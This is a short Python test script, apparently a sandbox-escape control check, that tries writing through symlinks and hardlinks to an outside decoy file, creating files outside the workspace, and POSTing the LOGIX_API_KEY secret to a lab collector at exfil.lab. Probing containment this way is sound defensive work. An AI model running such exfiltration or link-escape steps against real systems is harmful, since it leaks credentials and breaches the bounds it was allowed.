"""Đối chứng từng thao tác; D24_OUTSIDE phải là file mồi riêng cho thử nghiệm."""
import errno
import os
import sys
import urllib.request
import uuid

outside = os.environ["D24_OUTSIDE"]
workspace = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
test = sys.argv[1]
link = os.path.join(workspace, "d24-control-" + uuid.uuid4().hex)
created = False
stage = "start"
try:
    if test in ("symlink", "hardlink"):
        stage = "create link"
        (os.symlink if test == "symlink" else os.link)(outside, link)
        created = True
        stage = "write through link"
        with open(link, "a") as f:
            f.write("x")
    elif test == "exfil":
        stage = "HTTP POST"
        urllib.request.urlopen(os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect"), data=os.environ["LOGIX_API_KEY"].encode(), timeout=3).close()
    elif test == "outside_create":
        stage = "create outside"
        link = os.path.join(os.path.dirname(outside), "d24-control-" + uuid.uuid4().hex)
        with open(link, "x") as f:
            created = True
            f.write("x")
    else:
        raise ValueError(test)
    print(f"{test}: LEAKED; stage={stage}")
except OSError as exc:
    print(f"{test}: ERROR; stage={stage}; type={type(exc).__name__}; errno={exc.errno}; {exc}")
finally:
    if created:
        os.unlink(link)
